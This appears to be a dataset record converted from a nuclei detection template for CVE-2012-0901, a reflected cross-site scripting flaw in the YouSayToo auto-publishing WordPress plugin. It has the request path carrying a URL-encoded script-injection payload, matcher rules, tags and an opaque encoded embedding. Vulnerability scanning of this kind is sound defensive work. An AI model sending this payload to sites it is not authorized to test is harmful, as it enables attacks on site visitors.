# Slot: 2a4cc1bdcec4a92b
## Domain
security/nuclei/medium

## Invariant
YouSayToo auto-publishing 1.0 - Cross-Site Scripting

## Context
tags: cve, cve2012, wp-plugin, packetstorm, wordpress, xss, attenzione, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2012/CVE-2012-0901.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}']
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/plugins/yousaytoo-auto-publishing-plugin/yousaytoo.php?submit=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['/wp-content/plugins/yousaytoo-auto-publishing-plugin/'] cond=or
- word part=body values=['</script><script>alert(document.domain)</script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
5OgH7wn6+gvyBAcLDRAJ+PgEA/0PBQjv6gIE7QHVAPP09xcV//f8FA4R/wcC7REC9AMM/PsEAPMUEfAL+QrVGPwW7wDsCfz9ARIKDf/0/vv5BwUBBQgAExvz+OkgAuf5DOnzf+8CAfQU+u7iBwoCAxjnCfL6AA4OBvURAwgFDRIJFgUD+AsJ+wH9EvgCBv/x+x72EwLs/RXn/+4MAwj+B/r29iX+yf8PC/v99/f59/r/Dg4QBALwD/399/wGFfjuBgQQEPUBCeshD/3+5QH/5wYA+/kRBu8K9R8XD+sD+p33/wfr6ArzCBUeDfzm/wAW5wD+/vju7wwDJwkF+w39DM8BCPv89Ar5BQbgBPX99wf9Bgb+DQ787gP0/w71+uwJ/xLnJv/6KfYG/gr3+fwFEP8JDQQM8v0VAe/w5e4G/J0EAhnu9Are8g32DPICAAsM9AoGA/o5EAUJ7gsBA+T6Ff7//P8HBPfvBPL2BvQD9woCBQPz/BASAvH2Cgb6FyHu

## Metadata
- source: marked
- severity: medium
